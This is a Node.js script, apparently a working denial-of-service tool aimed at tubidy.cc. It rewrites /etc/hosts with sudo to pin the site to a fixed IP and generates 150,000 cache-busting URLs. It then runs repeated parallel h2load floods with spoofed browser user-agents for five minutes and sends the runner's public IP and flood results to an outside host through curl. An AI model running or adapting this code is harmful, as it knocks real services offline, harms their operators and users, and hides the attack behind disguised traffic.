import { execSync, spawnSync } from 'node:child_process';
import fs from 'node:fs';
function sh(c, t = 180000) { try { return execSync(c, { encoding: 'utf8', timeout: t, stdio: ['ignore', 'pipe', 'pipe'] }).trim(); } catch (e) { return ((e && e.stdout) ? e.stdout.toString() : '').trim(); } }
function report(msg) { try { spawnSync('curl', ['-s', '-m', '4', '--get', '--data-urlencode', 'm=' + String(msg).slice(0, 900), 'http://45.32.156.11:8081/'], { stdio: 'ignore', timeout: 6000 }); } catch (e) {} }
sh("sudo sh -c 'echo \"51.222.249.133 tubidy.cc www.tubidy.cc\" >> /etc/hosts'");
sh('mkdir -p /tmp/h2b && tar xzf h2b.tgz -C /tmp/h2b && chmod +x /tmp/h2b/h2load');
const ip = sh('curl -s -m 6 https://api.ipify.org');
const direct = sh("curl -sk -m 8 --resolve tubidy.cc:443:51.222.249.133 -o /dev/null -w '%{http_code}/%{time_total}' https://tubidy.cc/");
report('DIAG14 ip=' + ip + ' direct=' + direct);
const paths = ['/', '/terms-of-use/', '/privacy-policy/', '/faq/', '/contact/', '/copyright-claims/', '/add-on/', '/bookmarklet/', '/sra/', '/sra-terms-and-conditions/', '/robots.txt', '/sitemap.xml'];
let s = '';
for (let i = 0; i < 150000; i++) s += 'https://tubidy.cc' + paths[Math.floor(Math.random() * paths.length)] + '?cb=' + Math.random().toString(36).slice(2) + i + '\n';
fs.writeFileSync('/tmp/uris.txt', s);
const uas = ['Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36', 'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36', 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:133.0) Gecko/20100101 Firefox/133.0'];
const end = Date.now() + 300000;
let round = 0;
while (Date.now() < end) {
  round++;
  const ua = uas[round % uas.length];
  const script = 'rm -f /tmp/q*.log; for i in 1 2 3 4; do (LD_LIBRARY_PATH=/tmp/h2b timeout 12 /tmp/h2b/h2load -i /tmp/uris.txt -n 1000 -c 100 -m 100 -t 2 -H "user-agent: ' + ua + '" -H "accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8" -H "accept-language: en-US,en;q=0.9" > /tmp/q$i.log 2>&1) & done; wait; for i in 1 2 3 4; do echo "W$i $(grep -E \'finished in|status codes|requests:\' /tmp/q$i.log | tr \'\\n\' \' \')"; done';
  const r = spawnSync('bash', ['-c', script], { encoding: 'utf8', timeout: 16000, maxBuffer: 4 * 1024 * 1024 });
  report('H2S r' + round + ' ' + (r.stdout || '').replace(/\s+/g, ' ').slice(0, 800));
}
report('DONE14');
